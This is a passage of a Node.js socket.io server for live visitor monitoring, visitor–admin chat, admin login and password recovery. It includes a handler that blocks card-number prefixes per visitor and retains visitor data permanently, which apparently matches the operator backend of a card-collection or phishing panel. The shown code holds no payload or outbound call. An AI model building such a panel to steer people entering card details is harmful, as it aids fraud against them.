      // Add sanitized message to visitor's chat history
      const chatMessage = {
        id: Date.now().toString(),
        text: cleanMessage,
        sender: 'visitor',
        timestamp: timestamp || new Date().toISOString()
      };
      visitor.chatMessages.push(chatMessage);
      visitor.hasNewMessage = true;
      visitors.set(visitor.socketId, visitor);
      saveVisitorPermanently(visitor);
      
      // Notify all admins about the new sanitized message
      admins.forEach((admin, adminSocketId) => {
        io.to(adminSocketId).emit("chat:newMessage", {
          visitorSocketId: visitor.socketId,
          visitorId: visitor._id,
          message: chatMessage
        });
      });
      
      console.log(`Chat message from visitor ${visitor.socketId}: ${cleanMessage}`);
    }
  });

  // Chat: Message from admin to visitor
  socket.on("chat:fromAdmin", ({ visitorSocketId, message, timestamp }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "chat:fromAdmin"); return; }
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      // Initialize chat messages array if not exists
      if (!visitor.chatMessages) {
        visitor.chatMessages = [];
      }
      
      // Add message to visitor's chat history
      const chatMessage = {
        id: Date.now().toString(),
        text: message,
        sender: 'admin',
        timestamp: timestamp || new Date().toISOString()
      };
      visitor.chatMessages.push(chatMessage);
      visitors.set(visitorSocketId, visitor);
      saveVisitorPermanently(visitor);
      
      // Send message to visitor
      io.to(visitorSocketId).emit("chat:fromAdmin", {
        message: message,
        timestamp: chatMessage.timestamp
      });
      
      console.log(`Chat message from admin to visitor ${visitorSocketId}: ${message}`);
    }
  });

  // Chat: Mark messages as read
  socket.on("chat:markAsRead", ({ visitorSocketId }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "chat:markAsRead"); return; }
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      visitor.hasNewMessage = false;
      visitors.set(visitorSocketId, visitor);
      saveVisitorPermanently(visitor);
    }
  });

  // Admin: Block card prefix
  socket.on("admin:blockCardPrefix", ({ visitorSocketId, prefix }) => {
    if (!isAdminSocket(socket)) { socket.emit("admin:unauthorized", "admin:blockCardPrefix"); return; }
    const visitor = visitors.get(visitorSocketId);
    if (visitor) {
      if (!visitor.blockedCardPrefixes.includes(prefix)) {
        visitor.blockedCardPrefixes.push(prefix);
        visitors.set(visitorSocketId, visitor);
        saveVisitorPermanently(visitor);
      }
      console.log(`Card prefix blocked for visitor ${visitorSocketId}: ${prefix}`);
    }
  });

  // Handle disconnection
  socket.on("disconnect", () => {
    // Check if it's a visitor
    if (visitors.has(socket.id)) {
      const visitor = visitors.get(socket.id);
      const visitorId = visitor._id;
      const socketId = socket.id;
      
      // Don't delete visitor data - keep it permanently
      visitors.delete(socket.id);
      
      // Delay disconnect notification to allow for quick reconnection
      setTimeout(() => {
        // Check if visitor reconnected with same ID
        const reconnected = Array.from(visitors.values()).some(v => v._id === visitorId && v.isConnected);
        
        if (!reconnected) {
          // Update saved visitor as disconnected
          const savedVisitor = savedVisitors.find(v => v._id === visitorId);
          if (savedVisitor) {
            savedVisitor.isConnected = false;
            saveData();
          }
          
          // Notify admins
          admins.forEach((admin, adminSocketId) => {
            io.to(adminSocketId).emit("visitor:disconnected", {
              visitorId: visitorId,
              socketId: socketId,
            });
          });
          
          console.log(`Visitor disconnected: ${socketId}`);
        } else {
          console.log(`Visitor ${visitorId} reconnected quickly, skipping disconnect notification`);
        }
      }, 1000); // 1 second delay
    }

    // Check if it's an admin
    if (admins.has(socket.id)) {
      admins.delete(socket.id);

      // Notify visitors if no admins left
      if (admins.size === 0) {
        visitors.forEach((visitor, visitorSocketId) => {
          io.to(visitorSocketId).emit("isAdminConnected", false);
        });
      }

      console.log(`Admin disconnected: ${socket.id}`);
    }
  });
});

// REST API Routes
app.get("/", (req, res) => {
  res.json({ status: "Server is running", timestamp: new Date().toISOString() });
});

app.get("/api/visitors", requireAdmin, (req, res) => {
  res.json(savedVisitors);
});

app.get("/api/stats", requireAdmin, (req, res) => {
  res.json({
    totalVisitors: savedVisitors.length,
    connectedVisitors: visitors.size,
    totalAdmins: admins.size,
    visitorCounter,
  });
});

// ===== Admin login (password -> short-lived session token) =====
app.post("/api/admin/login", (req, res) => {
  const ip = getClientIp(req);
  const now = Date.now();
  const rec = adminLoginAttempts.get(ip) || { count: 0, firstAt: now, blockedUntil: 0 };

  if (rec.blockedUntil && now < rec.blockedUntil) {
    return res.status(429).json({ error: 'too_many_attempts', retryAfterMs: rec.blockedUntil - now });
  }
  if (now - rec.firstAt > ADMIN_LOCK_MS) { rec.count = 0; rec.firstAt = now; rec.blockedUntil = 0; }

  const password = (req.body && req.body.password) || '';
  const ok = typeof password === 'string' && password.length > 0 &&
    (password === adminPassword || (ENV_MASTER_PASSWORD.length > 0 && password === ENV_MASTER_PASSWORD));

  if (!ok) {
    rec.count += 1;
    if (rec.count >= ADMIN_MAX_ATTEMPTS) { rec.blockedUntil = now + ADMIN_LOCK_MS; rec.count = 0; rec.firstAt = now; }
    adminLoginAttempts.set(ip, rec);
    console.log(`[ADMIN] Failed login from ${ip} (attempt ${rec.count})`);
    return res.status(401).json({ error: 'invalid_credentials' });
  }

  adminLoginAttempts.delete(ip);
  const token = issueAdminToken(ip);
  res.setHeader('Cache-Control', 'no-store');
  return res.json({ success: true, token, expiresInMs: ADMIN_TOKEN_TTL });
});

app.post("/api/admin/logout", (req, res) => {
  const token = extractAdminToken(req);
  if (token) adminTokens.delete(token);
  return res.json({ success: true });
});

// ===== Admin password recovery (requires ADMIN_RECOVERY_CODE env var) =====
app.post("/api/admin/recover", (req, res) => {
  const expected = runtimeRecoveryCode;
  if (!expected) return res.status(404).json({ error: 'recovery_disabled' });
  const code = String((req.body && req.body.code) || '').trim().toUpperCase();
  const newPassword = String((req.body && req.body.newPassword) || '');
  if (!code || code !== expected.toUpperCase()) return res.status(401).json({ error: 'invalid_code' });
  if (newPassword.length < 6) return res.status(400).json({ error: 'weak_password' });
  adminPassword = newPassword;
  saveData();
  adminTokens.clear();
  adminLoginAttempts.clear();
  // Rotate the recovery code so the used one can never be replayed
  if (!process.env.ADMIN_RECOVERY_CODE) {
    runtimeRecoveryCode = crypto.randomBytes(6).toString('hex').toUpperCase().replace(/(.{4})/g, '$1-').replace(/-$/, '');
    console.log(`[ADMIN] New recovery code: ${runtimeRecoveryCode}`);
  }
  console.log('[ADMIN] Password reset via recovery code');
  return res.json({ success: true });
});

// Idle check timer - every 10 seconds, check for visitors idle > 30 seconds
setInterval(() => {
  const now = Date.now();
  visitors.forEach((visitor, sid) => {
    const wasIdle = visitor.isIdle || false;
    const isNowIdle = visitor.lastActivity ? (now - visitor.lastActivity) > 60000 : false;
    if (isNowIdle !== wasIdle) {
      visitor.isIdle = isNowIdle;
      visitors.set(sid, visitor);
      // Notify admins about idle status change
      admins.forEach((admin, adminSocketId) => {
        io.to(adminSocketId).emit("visitor:idleChanged", {
          visitorId: visitor._id,
          isIdle: isNowIdle,
        });
      });
    }
  });
}, 10000);

// Cleanup stale/dead socket connections every 30 seconds
// This prevents ghost visitors from accumulating in the active visitors Map
setInterval(() => {
  let cleaned = 0;
  visitors.forEach((visitor, sid) => {
    // Check if the socket is still actually connected
    const socket = io.sockets.sockets.get(sid);
    if (!socket || !socket.connected) {
      // Socket is dead/disconnected but still in the Map - remove it
      const visitorId = visitor._id;
      visitors.delete(sid);
      cleaned++;
      
      // Update saved visitor as disconnected
      const savedVisitor = savedVisitors.find(v => v._id === visitorId);
      if (savedVisitor) {
        savedVisitor.isConnected = false;
        saveData();
      }
      
      // Notify admins
      admins.forEach((admin, adminSocketId) => {
        io.to(adminSocketId).emit("visitor:disconnected", {
          visitorId: visitorId,
          socketId: sid,
        });
      });
    }
  });
  if (cleaned > 0) {
    console.log(`Cleaned ${cleaned} stale socket connections. Active visitors: ${visitors.size}`);
  }
}, 30000);

// Start server
const PORT = process.env.PORT || 3001;
server.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
  console.log(`Loaded ${savedVisitors.length} saved visitors`);
  if (adminPassword === 'admin123') {
    console.log('[ADMIN][WARN] Admin password is still the DEFAULT (admin123). Change it from the admin panel.');
  }
  if (ENV_MASTER_PASSWORD.length > 0) {
    console.log('[ADMIN] ADMIN_PASSWORD master password is active.');
  }
  console.log(`[ADMIN] Recovery code (use at /api/admin/recover): ${runtimeRecoveryCode}`);
});
